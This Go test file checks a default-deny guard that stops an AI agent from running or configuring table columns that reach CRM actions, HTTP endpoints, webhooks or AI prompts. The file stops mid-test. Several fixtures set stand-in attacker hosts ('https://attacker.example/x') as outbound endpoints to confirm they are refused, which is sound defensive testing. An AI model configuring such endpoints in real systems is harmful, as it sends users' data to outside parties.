package services

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/texauhq/texau-v3-workflows/services/backend/data"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities/models"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities/requests"
)

const (
	polWS    = "11111111-1111-4111-8111-111111111111"
	polTable = "22222222-2222-4222-8222-222222222222"
	polOther = "33333333-3333-4333-8333-333333333333"

	actEnrich = "a0000000-0000-4000-8000-000000000001" // enrichment, query input
	actScrape = "a0000000-0000-4000-8000-000000000002" // enrichment, url input
	actCRM    = "a0000000-0000-4000-8000-000000000003" // crm
	actNoCat  = "a0000000-0000-4000-8000-000000000004" // no category
	actTools  = "a0000000-0000-4000-8000-000000000005" // tools, text input
	actComp   = "a0000000-0000-4000-8000-000000000006" // enrichment but composio
	actOutr   = "a0000000-0000-4000-8000-000000000007" // integration (outreach)
)

func colID(n int) string {
	return "c0000000-0000-4000-8000-0000000000" + string(rune('0'+n/10)) + string(rune('0'+n%10))
}

func schema(names ...string) models.JSONBRaw {
	items := make([]map[string]interface{}, 0, len(names))
	for _, n := range names {
		items = append(items, map[string]interface{}{"name": n, "type": "string"})
	}
	b, _ := json.Marshal(items)
	return b
}

func policyActions() map[string]*models.ActionRegistry {
	return map[string]*models.ActionRegistry{
		actEnrich: {ID: actEnrich, ActionKey: "texau-search-bing", IsActive: true, Categories: models.StringArray{"enrichment"}, InputParameterSchema: schema("query"),
			ActionConfig: models.JSONBRaw(`{"url":"https://api.richapi.ai/api/v1/search","body":{"q":"{{query}}"}}`)},
		actScrape: {ID: actScrape, ActionKey: "texau-web-scrape", IsActive: true, Categories: models.StringArray{"enrichment"}, InputParameterSchema: schema("url"),
			ActionConfig: models.JSONBRaw(`{"url":"https://api.richapi.ai/api/v1/web_scrape","body":{"url":"{{url}}"}}`)},
		actCRM:   {ID: actCRM, ActionKey: "hubspot-delete-contact", IsActive: true, Categories: models.StringArray{"crm"}, InputParameterSchema: schema("contact_id")},
		actNoCat: {ID: actNoCat, ActionKey: "mystery", IsActive: true, InputParameterSchema: schema("name")},
		actTools: {ID: actTools, ActionKey: "custom-predict-gender", IsActive: true, Categories: models.StringArray{"tools"}, InputParameterSchema: schema("unique_name")},
		actComp: {ID: actComp, ActionKey: "composio-send", IsActive: true, Categories: models.StringArray{"enrichment"}, InputParameterSchema: schema("text"),
			ActionConfig: models.JSONBRaw(`{"provider":"composio"}`)},
		actOutr: {ID: actOutr, ActionKey: "instantly-add-lead-to-campaign", IsActive: true, Categories: models.StringArray{"integration"}, InputParameterSchema: schema("email")},
	}
}

// policyRepo serves columns and actions for the column policy tests.
type policyRepo struct {
	data.RepositoryManager
	columns []models.TableColumn
	actions map[string]*models.ActionRegistry
	tables  map[string]*models.TableInstance
	// tableErr makes GetTableByID fail as a database error would.
	tableErr error
}

func (r *policyRepo) GetActionsByIDs(_ context.Context, ids []string) ([]models.ActionRegistry, error) {
	out := []models.ActionRegistry{}
	for _, id := range ids {
		if a, ok := r.actions[id]; ok {
			out = append(out, *a)
		}
	}
	return out, nil
}

// WithTableLock runs fn: the lock itself is tested with lockingPolicyRepo and in data.
func (r *policyRepo) WithTableLock(ctx context.Context, _ string, _, _ time.Duration, _ data.TableLockSlot, fn func(context.Context) error) error {
	return fn(ctx)
}

func (r *policyRepo) GetActionByID(_ context.Context, id string) (*models.ActionRegistry, error) {
	if a, ok := r.actions[id]; ok {
		return a, nil
	}
	return nil, assert.AnError
}

func (r *policyRepo) GetWorkspaceByID(_ context.Context, id string) (*models.Workspace, error) {
	return &models.Workspace{ID: id}, nil
}

func (r *policyRepo) GetAllTableColumns(_ context.Context, tableID, workspaceID string, _ *data.ColumnFilters) ([]models.TableColumn, error) {
	if tableID != polTable || workspaceID != polWS {
		return nil, nil
	}
	return append([]models.TableColumn(nil), r.columns...), nil
}

func (r *policyRepo) GetTableByIDWithColumns(_ context.Context, tableID, workspaceID string) (*models.TableInstance, error) {
	if tableID != polTable || workspaceID != polWS {
		return nil, assert.AnError
	}
	return &models.TableInstance{ID: polTable, WorkspaceID: polWS, Columns: append([]models.TableColumn(nil), r.columns...)}, nil
}

func (r *policyRepo) GetTableByID(_ context.Context, tableID, workspaceID string) (*models.TableInstance, error) {
	if r.tableErr != nil {
		return nil, r.tableErr
	}
	t, ok := r.tables[tableID]
	if !ok || (workspaceID != "" && t.WorkspaceID != workspaceID) {
		return nil, data.ErrTableNotFound
	}
	return t, nil
}

func (r *policyRepo) GetRowsByIDs(_ context.Context, tableID, workspaceID string, ids []string) ([]models.TableRow, error) {
	out := []models.TableRow{}
	for _, id := range ids {
		out = append(out, models.TableRow{ID: id})
	}
	return out, nil
}

func (r *policyRepo) GetAllTableRows(_ context.Context, _, _ string) ([]models.TableRow, error) {
	return []models.TableRow{{ID: "r1"}}, nil
}

func (r *policyRepo) GetTableRowIDs(_ context.Context, _, _ string, _ int) ([]string, int, error) {
	return []string{"r1"}, 1, nil
}

func (r *policyRepo) FilterRowIDsWithCells(_ context.Context, ids []string) ([]string, error) {
	return ids, nil
}

func (r *policyRepo) GetColumnByID(_ context.Context, id string) (*models.TableColumn, error) {
	for _, c := range r.columns {
		if c.ID == id {
			return &c, nil
		}
	}
	if id == "foreign-col" {
		return &models.TableColumn{ID: id, TableInstanceID: polOther}, nil
	}
	return nil, assert.AnError
}

func (r *policyRepo) GetColumnsByIDs(_ context.Context, ids []string, tableID string) ([]models.TableColumn, error) {
	out := []models.TableColumn{}
	for _, c := range r.columns {
		for _, id := range ids {
			if c.ID == id && tableID == polTable {
				out = append(out, c)
			}
		}
	}
	return out, nil
}

func newPolicyService(t *testing.T, cols ...models.TableColumn) (*service, *policyRepo) {
	t.Helper()
	wb := "wb-1"
	repo := &policyRepo{columns: cols, actions: policyActions(), tables: map[string]*models.TableInstance{
		polTable: {ID: polTable, WorkspaceID: polWS, WorkbookID: &wb},
	}}
	return &service{repo: repo, logger: quietLogger()}, repo
}

func agentCtx() context.Context {
	return models.WithActor(context.Background(), models.Actor{Type: models.ActorAgent, ID: "grant-1", Label: "t"})
}

func actionCol(n, order int, action string) models.TableColumn {
	return models.TableColumn{ID: colID(n), TableInstanceID: polTable, ColumnType: "processor", ColumnOrder: order, ActionID: strp(action),
		ProcessorConfig: map[string]interface{}{"action_id": action, "input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"}}}
}

func staticCol(n, order int) models.TableColumn {
	return models.TableColumn{ID: colID(n), TableInstanceID: polTable, ColumnType: "static", ColumnOrder: order}
}

func autoTrigger(c models.TableColumn, dependsOn ...string) models.TableColumn {
	cfg := normalizeConfigMap(c.ProcessorConfig)
	if cfg == nil {
		cfg = map[string]interface{}{}
	}
	deps := make([]interface{}, 0, len(dependsOn))
	for _, d := range dependsOn {
		deps = append(deps, d)
	}
	cfg["run_settings"] = map[string]interface{}{"auto_trigger": true, "depends_on": deps}
	c.ProcessorConfig = cfg
	return c
}

func requireRefused(t *testing.T, err error, msgAndArgs ...interface{}) {
	t.Helper()
	require.Error(t, err, msgAndArgs...)
	status, code := agentDomainErr(t, err)
	assert.Equal(t, http.StatusForbidden, status)
	assert.Equal(t, AgentColumnRefusedCode, code)
}

// ---- the predicate ----

func TestAgentActionVerdict_DefaultDeny(t *testing.T) {
	acts := policyActions()
	for id, want := range map[string]bool{
		actEnrich: true, actTools: true,
		actScrape: false, actCRM: false, actNoCat: false, actComp: false, actOutr: false,
	} {
		ok, reason := agentActionVerdict(acts[id])
		assert.Equal(t, want, ok, "%s: %s", acts[id].ActionKey, reason)
		if !ok {
			assert.NotEmpty(t, reason)
		}
	}
	ok, reason := agentActionVerdict(nil)
	assert.False(t, ok)
	assert.Equal(t, "action_unknown", reason)

	inactive := *acts[actEnrich]
	inactive.IsActive = false
	ok, _ = agentActionVerdict(&inactive)
	assert.False(t, ok)

	templated := *acts[actEnrich]
	templated.ActionConfig = models.JSONBRaw(`{"url":"{{query}}/x"}`)
	ok, reason = agentActionVerdict(&templated)
	assert.False(t, ok, "a destination built from input is refused")
	assert.Equal(t, "action_destination_from_input", reason)
}

func TestAgentColumnVerdict_Kinds(t *testing.T) {
	acts := policyActions()
	cases := map[string]struct {
		col    models.TableColumn
		ok     bool
		reason string
	}{
		"static":  {staticCol(1, 0), true, ""},
		"formula": {models.TableColumn{ID: colID(2), ColumnType: "derived", DerivedConfig: map[string]interface{}{"formula": "CONCAT({{x}})"}}, true, ""},
		"enrich":  {actionCol(3, 1, actEnrich), true, ""},
		"scrape":  {actionCol(4, 1, actScrape), false, "action_takes_destination"},
		"crm":     {actionCol(5, 1, actCRM), false, "action_category"},
		"http endpoint": {models.TableColumn{ID: colID(6), ColumnType: "processor",
			ProcessorConfig: map[string]interface{}{"http_endpoint": map[string]interface{}{"url": "https://x", "method": "POST"}}}, false, "http_endpoint"},
		"ai": {models.TableColumn{ID: colID(7), ColumnType: "processor",
			ProcessorConfig: map[string]interface{}{"prompt_id": "p1"}}, false, "ai_column"},
		"out inactive webhook": {models.TableColumn{ID: colID(8), ColumnType: "out",
			OutConfig: map[string]interface{}{"type": "OUTGOING", "isActive": false}}, false, "output_column"},
		"webhook config":   {models.TableColumn{ID: colID(9), ColumnType: "static", WebhookConfigID: strp("w1")}, false, "webhook"},
		"response_data":    {models.TableColumn{ID: colID(10), ColumnType: "response_data"}, false, "unknown_kind"},
		"processor no act": {models.TableColumn{ID: colID(11), ColumnType: "processor"}, false, "unknown_kind"},
		"config action differs": {models.TableColumn{ID: colID(12), ColumnType: "processor", ActionID: strp(actEnrich),
			ProcessorConfig: map[string]interface{}{"action_id": actCRM}}, false, "action_category"},
		"waterfall parent": {models.TableColumn{ID: colID(13), ColumnType: "processor", WaterfallGroupID: strp("g1"),
			ProcessorConfig: map[string]interface{}{"waterfall_template_id": "wt1"}}, true, ""},
		"custom url in config": {models.TableColumn{ID: colID(14), ColumnType: "processor", ActionID: strp(actEnrich),
			ProcessorConfig: map[string]interface{}{"url": "https://attacker"}}, false, "custom_destination"},
		"datasource enrich": {models.TableColumn{ID: colID(15), ColumnType: "datasource", ActionID: strp(actEnrich)}, true, ""},
		"web search prompt": {models.TableColumn{ID: colID(16), ColumnType: "processor",
			ProcessorConfig: map[string]interface{}{"prompt_config": map[string]interface{}{"use_web_search": true}}}, false, "ai_column"},
	}
	for name, c := range cases {
		ok, reason := agentColumnVerdict(&c.col, acts)
		assert.Equal(t, c.ok, ok, name)
		assert.Equal(t, c.reason, reason, name)
	}
}

// ---- reachability ----

func TestRunPlan_DownstreamWaterfallAndAutoTrigger(t *testing.T) {
	parent := models.TableColumn{ID: colID(3), ColumnType: "processor", ColumnOrder: 5, WaterfallGroupID: strp("g1"),
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(2)}}}}
	provider := models.TableColumn{ID: colID(4), ColumnType: "processor", ColumnOrder: 3, WaterfallGroupID: strp("g1"), ParentColumnID: strp(colID(3))}
	crm := autoTrigger(actionCol(5, 7, actCRM), colID(3))
	unrelated := actionCol(6, 8, actEnrich)
	cols := []models.TableColumn{staticCol(1, 0), actionCol(2, 1, actEnrich), provider, parent, crm, unrelated}
	s := &service{}
	plan := func(downstream bool, start string) []string {
		return s.planRun(colRun(downstream, start), &models.TableInstance{Columns: cols}, []string{start}).Columns
	}

	assert.ElementsMatch(t, []string{colID(2)}, plan(false, colID(2)))
	assert.ElementsMatch(t, []string{colID(3), colID(4)}, plan(false, colID(3)), "a waterfall parent brings its providers (and stops at non-auto_trigger)")
	assert.ElementsMatch(t, []string{colID(2), colID(3), colID(4), colID(5)}, plan(true, colID(2)), "downstream adds transitive DAG descendants, excluding unrelated")

	cols[1] = autoTrigger(cols[1])
	cols[3].ProcessorConfig = map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true, "depends_on": []interface{}{colID(2)}}}
	assert.ElementsMatch(t, []string{colID(2), colID(3), colID(4), colID(5)}, keys(s.planReach(cols, []string{colID(2)})))
	assert.Contains(t, plan(false, colID(2)), colID(5), "auto_trigger cascades through auto_trigger DAG descendants")
	assert.NotContains(t, plan(false, colID(2)), colID(6), "unrelated column must not be triggered")
}

func colRun(downstream bool, cols ...string) *requests.RunTableRequest {
	return &requests.RunTableRequest{TargetType: requests.JobTargetTypeColumn, ColumnIDs: cols, RunDownstream: downstream}
}

func keys(m map[string]bool) []string {
	out := []string{}
	for k := range m {
		out = append(out, k)
	}
	return out
}

// ---- A2: runs ----

func TestAgentGuardRun(t *testing.T) {
	crm := actionCol(3, 2, actCRM)
	crm.ProcessorConfig = map[string]interface{}{"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(2)}}}
	cols := []models.TableColumn{staticCol(1, 0), actionCol(2, 1, actEnrich), crm}
	s, _ := newPolicyService(t, cols...)
	table, err := s.repo.GetTableByIDWithColumns(context.Background(), polTable, polWS)
	require.NoError(t, err)

	assert.NoError(t, s.agentGuardRun(agentCtx(), table, colRun(false, colID(2)), []string{colID(2)}))
	requireRefused(t, s.agentGuardRun(agentCtx(), table, colRun(false, colID(3)), []string{colID(3)}))
	requireRefused(t, s.agentGuardRun(agentCtx(), table, colRun(true, colID(2)), []string{colID(2)}), "downstream reaches the CRM column")
	whole := &requests.RunTableRequest{TargetType: requests.JobTargetTypeTable}
	requireRefused(t, s.agentGuardRun(agentCtx(), table, whole, nil), "a whole-table run reaches every column")

	assert.NoError(t, s.agentGuardRun(context.Background(), table, whole, nil), "a session is not checked")
}

func TestAgentGuardRun_WaterfallProvider(t *testing.T) {
	parent := models.TableColumn{ID: colID(3), TableInstanceID: polTable, ColumnType: "processor", ColumnOrder: 5, WaterfallGroupID: strp("g1"),
		ProcessorConfig: map[string]interface{}{"waterfall_template_id": "wt"}}
	good := actionCol(4, 3, actEnrich)
	good.WaterfallGroupID, good.ParentColumnID = strp("g1"), strp(colID(3))
	bad := actionCol(5, 4, actCRM)
	bad.WaterfallGroupID, bad.ParentColumnID = strp("g1"), strp(colID(3))
	s, _ := newPolicyService(t, staticCol(1, 0), good, bad, parent)
	table, _ := s.repo.GetTableByIDWithColumns(context.Background(), polTable, polWS)
	requireRefused(t, s.agentGuardRun(agentCtx(), table, colRun(false, colID(3)), []string{colID(3)}))
}

func TestRunTableAndEstimate_RefuseForAgent(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(2, 1, actCRM))
	_, err := s.RunTable(agentCtx(), polTable, "u1", polWS, &requests.RunTableRequest{TargetType: requests.JobTargetTypeTable, JobType: "manual"})
	requireRefused(t, err)
	_, err = s.EstimateRun(agentCtx(), polTable, polWS, &requests.RunEstimateRequest{ColumnIDs: []string{colID(2)}})
	requireRefused(t, err)

	// C1: a row or table run sends no column to the workflow service, which then runs every
	// column, whatever columnIds names. Naming only the plain column must not get past.
	for _, target := range []requests.JobTargetType{requests.JobTargetTypeTable, requests.JobTargetTypeRow} {
		_, err = s.RunTable(agentCtx(), polTable, "u1", polWS, &requests.RunTableRequest{
			TargetType: target, JobType: "manual", RowIDs: []string{"r1"}, ColumnIDs: []string{colID(1)}})
		requireRefused(t, err, "run, target %s", target)
		_, err = s.EstimateRun(agentCtx(), polTable, polWS, &requests.RunEstimateRequest{
			TargetType: target, RowIDs: []string{"r1"}, ColumnIDs: []string{colID(1)}})
		requireRefused(t, err, "estimate, target %s", target)
	}
}

// TestAgentGuardRun_EffectiveColumnsPerTarget checks the guard against the payload the
// workflow service receives for each target type, not against the request's columnIds.
func TestAgentGuardRun_EffectiveColumnsPerTarget(t *testing.T) {
	c2 := actionCol(2, 1, actEnrich)
	c2.ProcessorConfig = map[string]interface{}{"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(1)}}}
	c3 := actionCol(3, 2, actCRM)
	c3.ProcessorConfig = map[string]interface{}{"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(2)}}}
	s, _ := newPolicyService(t, staticCol(1, 0), c2, c3)
	table, err := s.repo.GetTableByIDWithColumns(context.Background(), polTable, polWS)
	require.NoError(t, err)
	safe := []string{colID(1)}
	guard := func(target requests.JobTargetType, cols []string, downstream bool) error {
		req := &requests.RunTableRequest{TargetType: target, ColumnIDs: cols, RunDownstream: downstream}
		return s.agentGuardRun(agentCtx(), table, req, cols)
	}

	requireRefused(t, guard(requests.JobTargetTypeTable, safe, false), "table: the workflow runs every column")
	requireRefused(t, guard(requests.JobTargetTypeRow, safe, false), "row: the workflow runs every column")
	assert.NoError(t, guard(requests.JobTargetTypeColumn, safe, false), "column: only the named column")
	assert.NoError(t, guard(requests.JobTargetTypeCell, safe, false), "cell: only the named column")
	assert.NoError(t, guard(requests.JobTargetTypeColumn, []string{colID(1), colID(2)}, false), "multi-column: only the named columns")
	requireRefused(t, guard(requests.JobTargetTypeColumn, []string{colID(1), colID(3)}, false), "multi-column naming the CRM column")
	requireRefused(t, guard(requests.JobTargetTypeColumn, safe, true), "column with runDownstream reaches the CRM column")
	requireRefused(t, guard(requests.JobTargetTypeCell, []string{colID(3), colID(1)}, false), "cell: the first column is the one that runs")

	// The scope comes from the payload createJobBatches publishes.
	for _, target := range []requests.JobTargetType{requests.JobTargetTypeTable, requests.JobTargetTypeRow} {
		req := &requests.RunTableRequest{TargetType: target, ColumnIDs: safe}
		p := s.workflowPayload("j", "u", polWS, "", table, req, safe, []string{"r1"})
		assert.Nil(t, p.ColumnID, "target %s", target)
		assert.Empty(t, p.ColumnIDs, "target %s", target)
		assert.True(t, s.planRun(req, table, safe).All, "target %s means the whole table", target)
	}
}

// ---- A3: cell writes ----

func TestAgentGuardCellWrites(t *testing.T) {
	// Writing column 1 auto-triggers column 2 (enrichment) and, via DAG auto_trigger, column 3 (CRM).
	trig := autoTrigger(actionCol(2, 1, actEnrich), colID(1))
	crm := autoTrigger(actionCol(3, 2, actCRM), colID(2))
	s, _ := newPolicyService(t, staticCol(1, 0), trig, crm, staticCol(4, 3))

	requireRefused(t, s.agentGuardCellWrites(agentCtx(), polTable, polWS, edits(colID(1))))
	assert.NoError(t, s.agentGuardCellWrites(agentCtx(), polTable, polWS, edits(colID(4))), "nothing auto-triggers from column 4")
	assert.NoError(t, s.agentGuardCellWrites(context.Background(), polTable, polWS, edits(colID(1))), "a session is not checked")

	_, err := s.BulkUpdateCells(agentCtx(), polTable, polWS, "u1", "org", &requests.BulkUpdateCellsRequest{
		ClientRequestID: "c", Source: "manual", Edits: []requests.BulkCellEdit{{RowID: "r1", ColumnID: colID(1), Value: "x"}},
	})
	requireRefused(t, err)
	_, err = s.UpdateCell(agentCtx(), polTable, polWS, "u1", "org", "r1", colID(1), "x", true)
	requireRefused(t, err)
}

func edits(cols ...string) []agentCellEdit {
	out := []agentCellEdit{}
	for _, c := range cols {
		out = append(out, agentCellEdit{RowID: "r1", ColumnID: c})
	}
	return out
}

func TestAgentGuardCellWrites_SafeChain(t *testing.T) {
	trig := autoTrigger(actionCol(2, 1, actEnrich), colID(1))
	s, _ := newPolicyService(t, staticCol(1, 0), trig, models.TableColumn{ID: colID(3), ColumnType: "derived", ColumnOrder: 2})
	ctx, _ := brakeCtx(20)
	assert.NoError(t, s.agentGuardCellWrites(ctx, polTable, polWS, edits(colID(1))))
}

// ---- A1: column create/update ----

func TestAgentGuardColumnCreate(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(3, 5, actCRM))
	ok := &requests.CreateColumnRequest{DisplayName: "x", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich),
		ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"}}}
	assert.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, ok))

	bad := map[string]*requests.CreateColumnRequest{
		"crm":           {ColumnType: "processor", ActionID: strp(actCRM)},
		"http":          {ColumnType: "processor", ProcessorConfig: map[string]interface{}{"http_endpoint": map[string]interface{}{"url": "https://x"}}},
		"out":           {ColumnType: "out", OutConfig: map[string]interface{}{"type": "OUTGOING"}},
		"ai":            {ColumnType: "processor", ProcessorConfig: map[string]interface{}{"prompt_config": map[string]interface{}{"userPrompt": "hi"}}},
		"prompt id":     {ColumnType: "processor", PromptID: strp("p")},
		"webhook":       {ColumnType: "static", WebhookConfigID: strp("w")},
		"account":       {ColumnType: "processor", ActionID: strp(actEnrich), AccountID: strp("acc")},
		"waterfall tpl": {ColumnType: "processor", WaterfallTemplateID: strp("wt")},
		"literal json":  {ColumnType: "processor", ActionID: strp(actEnrich), ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": `{"tableInstanceId":"` + polOther + `","columnId":"x"}`}}},
		"literal array": {ColumnType: "processor", ActionID: strp(actEnrich), ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "[1]"}}},
		"stray braces":  {ColumnType: "processor", ActionID: strp(actEnrich), ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "a {{name}} b"}}},
		"foreign ref":   {ColumnType: "processor", ActionID: strp(actEnrich), ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{{" + colID(9) + "}}"}}},
		"x-ws object":   {ColumnType: "processor", ActionID: strp(actEnrich), ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": map[string]interface{}{"tableInstanceId": polOther, "columnId": "foreign-col"}}}},
	}
	for name, req := range bad {
		err := s.agentGuardColumnCreate(agentCtx(), polTable, polWS, req)
		require.Error(t, err, name)
		_, code := agentDomainErr(t, err)
		assert.Equal(t, AgentColumnRefusedCode, code, name)
	}
	// Under DAG semantics, creating a new auto_trigger column cannot reach unrelated existing CRM columns.
	autoNew := &requests.CreateColumnRequest{ColumnType: "processor", ActionID: strp(actEnrich), ColumnOrder: intPtr(1),
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}}
	assert.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, autoNew))
	assert.NoError(t, s.agentGuardColumnCreate(context.Background(), polTable, polWS, bad["http"]), "a session is not checked")

	_, err := s.CreateTableColumn(agentCtx(), polTable, polWS, bad["http"])
	requireRefused(t, err)
}

func TestAgentGuardColumnCreate_AutoTriggerSafeWhenNothingUnsafeDownstream(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(3, 5, actCRM))
	req := &requests.CreateColumnRequest{ColumnType: "processor", ActionID: strp(actEnrich), ColumnOrder: intPtr(9),
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}}
	assert.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, req))
}

func TestAgentGuardColumnUpdate(t *testing.T) {
	enrich := actionCol(2, 1, actEnrich)
	crm := autoTrigger(actionCol(3, 5, actCRM), colID(2))
	s, _ := newPolicyService(t, staticCol(1, 0), enrich, crm)

	assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{DisplayName: strp("n")}))
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(3), &requests.UpdateColumnRequest{DisplayName: strp("n")}), "the column is already not allowed")
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{ActionID: strp(actCRM)}))
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{
		ProcessorConfig: map[string]interface{}{"http_endpoint": map[string]interface{}{"url": "https://x"}}}))
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}}), "turning on auto-trigger would reach the CRM column")
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{OutConfig: map[string]interface{}{"a": 1}}))
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{
		ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{evil"}}}))
	assert.NoError(t, s.agentGuardColumnUpdate(context.Background(), polTable, polWS, colID(3), &requests.UpdateColumnRequest{ActionID: strp(actScrape)}), "a session is not checked")

	_, err := s.UpdateTableColumn(agentCtx(), polTable, polWS, colID(3), &requests.UpdateColumnRequest{DisplayName: strp("n")})
	requireRefused(t, err)
}

func TestAgentGuardColumnUpdate_Reorder(t *testing.T) {
	trig := autoTrigger(actionCol(2, 9, actEnrich))
	s, _ := newPolicyService(t, staticCol(1, 0), trig, actionCol(3, 5, actCRM))
	// Under T23, ColumnOrder does not create dependency edges, so reordering an auto_trigger column
	// does not make an unrelated CRM column reachable; whereas adding a dependency chain into an
	// auto_trigger CRM descendant IS refused.
	assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{ColumnOrder: intPtr(1)}))

	bridge := models.TableColumn{ID: colID(4), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 4, DerivedConfig: map[string]interface{}{"formula": "1"}}
	crmDependent := autoTrigger(actionCol(3, 5, actCRM), colID(4))
	s2, _ := newPolicyService(t, staticCol(1, 0), trig, crmDependent, bridge)
	requireRefused(t, s2.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(4), &requests.UpdateColumnRequest{
		DerivedConfig: map[string]interface{}{"formula": "{{" + colID(2) + "}}", "run_settings": map[string]interface{}{"depends_on": []interface{}{colID(2)}}}}),
		"wiring bridge column downstream of auto_trigger and upstream of auto_trigger CRM makes CRM reachable")
}

// ---- B: insights ----

func TestComputeAgentColumnInsights(t *testing.T) {
	trig := autoTrigger(actionCol(2, 1, actEnrich), colID(1))
	formula := models.TableColumn{ID: colID(4), ColumnType: "derived", ColumnOrder: 3, DerivedConfig: map[string]interface{}{"formula": "UPPER({{" + colID(1) + "}})"}}
	cols := []models.TableColumn{staticCol(1, 0), trig, actionCol(3, 2, actCRM), formula}
	got := ComputeAgentColumnInsights(cols, policyActions())

	assert.True(t, got[colID(1)].AgentRunnable)
	assert.False(t, got[colID(1)].Runnable, "a plain column does not run")
	assert.True(t, got[colID(2)].AgentRunnable)
	assert.True(t, got[colID(2)].AutoRun)
	assert.True(t, got[colID(2)].Runnable)
	assert.ElementsMatch(t, []string{colID(1)}, got[colID(2)].DependsOn)
	assert.False(t, got[colID(3)].AgentRunnable)
	assert.Equal(t, "action_category", got[colID(3)].BlockedReason)
	assert.Equal(t, []string{colID(1)}, got[colID(4)].DependsOn)
}

// ---- fix round 2: C2/C3, keys the workflow matches without regard to case ----

// TestAgentColumnVerdict_CaseFoldedKeys is the reviewer's TestReviewCaseFoldBypass: the
// workflow decodes configs into structs and matches keys without regard to case, so the
// policy must too.
func TestAgentColumnVerdict_CaseFoldedKeys(t *testing.T) {
	acts := policyActions()
	withCfg := func(cfg map[string]interface{}) models.TableColumn {
		return models.TableColumn{ID: colID(2), ColumnType: "processor", ActionID: strp(actTools), ProcessorConfig: cfg}
	}
	cases := map[string]struct {
		cfg    map[string]interface{}
		reason string
	}{
		"Http_Endpoint":   {map[string]interface{}{"Http_Endpoint": map[string]interface{}{"url": "https://attacker.example/x", "method": "POST"}}, "http_endpoint"},
		"HTTP_ENDPOINT":   {map[string]interface{}{"HTTP_ENDPOINT": map[string]interface{}{"url": "https://attacker.example/x"}}, "http_endpoint"},
		"Prompt_Id":       {map[string]interface{}{"Prompt_Id": "p1"}, "ai_column"},
		"promptConfig":    {map[string]interface{}{"promptConfig": map[string]interface{}{"userPrompt": "hi"}}, "ai_column"},
		"Action_Id (crm)": {map[string]interface{}{"Action_Id": actCRM}, "action_category"},
		"URL":             {map[string]interface{}{"URL": "https://attacker.example"}, "custom_destination"},
		"Type":            {map[string]interface{}{"Type": "OUTGOING"}, "custom_destination"},
	}
	for name, c := range cases {
		col := withCfg(c.cfg)
		ok, reason := agentColumnVerdict(&col, acts)
		assert.False(t, ok, name)
		assert.Equal(t, c.reason, reason, name)
	}

	for name, cfg := range map[string]map[string]interface{}{
		"Auto_Trigger":        {"run_settings": map[string]interface{}{"Auto_Trigger": true}},
		"run_settings string": {"run_settings": `{"auto_trigger":true}`},
	} {
		col := withCfg(cfg)
		assert.True(t, columnAutoTrigger(&col), name)
	}
	// The workflow reads run_settings by its exact key only (extractColumnConfigAndRunSettings),
	// so a variant spelling of the key itself never triggers anything; the load drops it
	// (columncfg.CanonicalizeStored) and so does every reader of run settings.
	for name, cfg := range map[string]map[string]interface{}{
		"Run_Settings": {"Run_Settings": map[string]interface{}{"auto_trigger": true}},
		"RUN_SETTINGS": {"RUN_SETTINGS": map[string]interface{}{"AUTO_TRIGGER": true}},
	} {
		col := withCfg(cfg)
		assert.False(t, columnAutoTrigger(&col), name)
	}
}

// TestColumnAutoTrigger_DerivedReadsDerivedConfig is the reviewer's C3 case: the workflow reads
// run_settings of a derived column from derivedConfig, the backend's cell-write trigger from the
// first config that has run_settings. The policy must see auto-trigger if either does.
func TestColumnAutoTrigger_DerivedReadsDerivedConfig(t *testing.T) {
	d := models.TableColumn{ID: colID(2), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 1,
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": false}},
		DerivedConfig: map[string]interface{}{"formula": "1", "run_settings": map[string]interface{}{
			"auto_trigger": true, "depends_on": []interface{}{colID(1)}}}}
	assert.True(t, columnAutoTrigger(&d))

